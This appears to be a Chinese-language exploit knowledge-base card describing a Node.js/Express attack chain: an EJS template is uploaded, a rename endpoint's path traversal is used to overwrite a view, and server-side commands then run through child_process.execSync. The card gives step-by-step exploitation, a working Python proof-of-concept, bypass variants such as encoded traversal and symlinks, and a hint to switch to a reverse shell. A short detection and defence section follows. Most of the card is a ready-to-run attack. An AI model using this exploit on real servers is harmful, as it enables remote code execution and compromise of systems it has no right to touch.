---
id: web-nodejs-ejs-upload-rename-traversal-view-overwrite-rce
title: 上传 EJS 模板后经 rename 路径穿越覆盖 views 模板：渲染时执行 Node 内嵌代码
type: scenario
domain: web
path: web/nodejs
technique: ejs-upload-rename-traversal-view-overwrite-rce
tags:
- nodejs
- express
- ejs
- file-upload
- path-traversal
- rename
- template-injection
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1084
  verified_at: '2026-12-12T18:07:44+08:00'
  notes: 已对照原文BandBomb节核对：upload落test.ejs、rename oldName/newName=../views/mortis.ejs、EJS内嵌process.mainModule.require(child_process).execSync(set)均一致；dedup_review与既有Express PUT写+模板名可控卡、extname空串卡的差异成立（入口与穿越原语不同）；原文未附回显截图，卡中已注明
url: /docs/web/nodejs/web-nodejs-ejs-upload-rename-traversal-view-overwrite-rce/
draft: false
kb_aliases:
- EJS 模板覆盖 RCE
- rename 路径穿越覆盖视图
- 上传 ejs 模板执行
- Express views 目录覆盖
- process.mainModule.require
---

# 一句话结论

上传接口允许上传任意内容的 `.ejs` 文件，随后 `rename` 接口对 `newName` 不做路径校验，传入 `../views/mortis.ejs` 即把上传的恶意模板重命名到 Express 的 views 目录、覆盖首页模板；访问首页触发 EJS 渲染，模板中的 `<%= process.mainModule.require("child_process").execSync("cmd") %>` 在服务端执行，返回命令输出，形成上传功能到 Node RCE 的完整链。

# 原理

- **上传只落文件**：`/upload` 把 multipart 文件写入上传目录（本例 `test.ejs`），此时文件内容不受限但尚未进入可执行上下文（EJS 模板只有在被 `res.render` 时才会编译执行）。
- **rename 穿越换目录**：`/rename` 接收 `oldName`、`newName` 两个 JSON 字段，直接用 `newName` 重命名文件；攻击者把 `newName` 设为 `../views/mortis.ejs`，`fs.rename` 或等价的路径拼接不校验 `..`，文件被移动到 `views/` 下并覆盖原有模板。
- **渲染即执行**：Express 的 `res.render('mortis')` 会读取 `views/mortis.ejs` 并用 EJS 编译；EJS 的 `<%= ... %>` 中的 JavaScript 在服务端执行，`process.mainModule.require("child_process").execSync("set")` 直接返回命令输出（Windows 用 `set`，Linux 可用 `id`/`cat /flag`）。
- **为什么完整**：上传提供“写入任意内容”，rename 提供“移动到任意路径”，视图渲染提供“执行”，三个普通功能叠加即构成 RCE；无需模板注入语法绕过。
- **前置信息**：需要知道 views 目录与模板名（本例首页模板 `mortis.ejs`），可从源码/报错/目录结构推断。

# 触发条件

- 存在可上传文件的上传接口，未限制扩展名/内容，或允许 `.ejs`。
- 存在重命名/移动接口，`oldName`/`newName` 可控且未做 `..`/绝对路径校验，能写到 views 目录。
- 应用使用 EJS（或其他会在渲染时执行代码的模板）且首页/可访问页面渲染的模板可被覆盖。
- 服务进程对 views 目录有写权限（通常与上传目录同用户）。

# 利用步骤

1. 探测上传接口与重命名接口（路径、字段名、返回格式）。
2. 上传恶意模板文件 `test.ejs`，内容如
   `<%= process.mainModule.require("child_process").execSync("id") %>`。
3. 调用 `/rename`，`oldName=test.ejs`、`newName=../views/mortis.ejs`，覆盖首页模板。
4. 访问首页/触发渲染的页面，响应中即包含命令输出。
5. 按需替换命令为读文件、反弹 shell 或写入后续载荷。

# PoC

```python
import requests

target = "http://target"
malicious = '<%= process.mainModule.require("child_process").execSync("id") %>'
requests.post(f"{target}/upload", files={"file": ("test.ejs", malicious)})
requests.post(f"{target}/rename", json={"oldName": "test.ejs", "newName": "../views/mortis.ejs"})
print(requests.get(target).text)
```

说明：原文脚本用 `set` 命令验证并打印首页响应（Windows 环境）；原文未附首页回显截图，本卡未复跑。

# 变体与关联

- 若 rename 只校验扩展名，可用双扩展名/大小写；若只允许上传目录内移动，可尝试 `..%2f`、绝对路径、符号链接。
- 覆盖目标可换成任何被渲染的模板、包含文件、配置文件；若模板引擎禁用 `process`，可换 `require` 的其他入口或通过模板语法调用全局对象。
- 关联：[[web-nodejs-express-view-ext-require-node-modules-rce]]（Express view engine 通过扩展名 `require` 任意模块的近似 RCE）、[[web-generic-file-upload-jms-backend-upload-rename-webshell]]（上传+重命名穿越写 webshell 的通用模式）。
- 边界：上传目录与 views 目录不在同一文件系统/容器、重命名做了 `path.basename` 或 `..` 校验、EJS 以沙箱/受限全局渲染时链失败。

# 检测与防御

- 检测：`/rename` 请求的 `newName` 含 `../` 或绝对路径；views 目录模板文件 mtime/内容异常变化；上传的 `.ejs` 被移动到视图目录；渲染请求响应中出现命令输出或异常子进程。
- 防御：上传仅允许白名单扩展名并对内容做校验；重命名只用 `path.basename` 并限制在上传目录内（`path.resolve` 后前缀校验）；views 目录对应用进程只读；EJS 使用 `escapeFunction`/受限全局，避免模板内可访问 `process`/`require`；按最小权限运行 Node 服务。
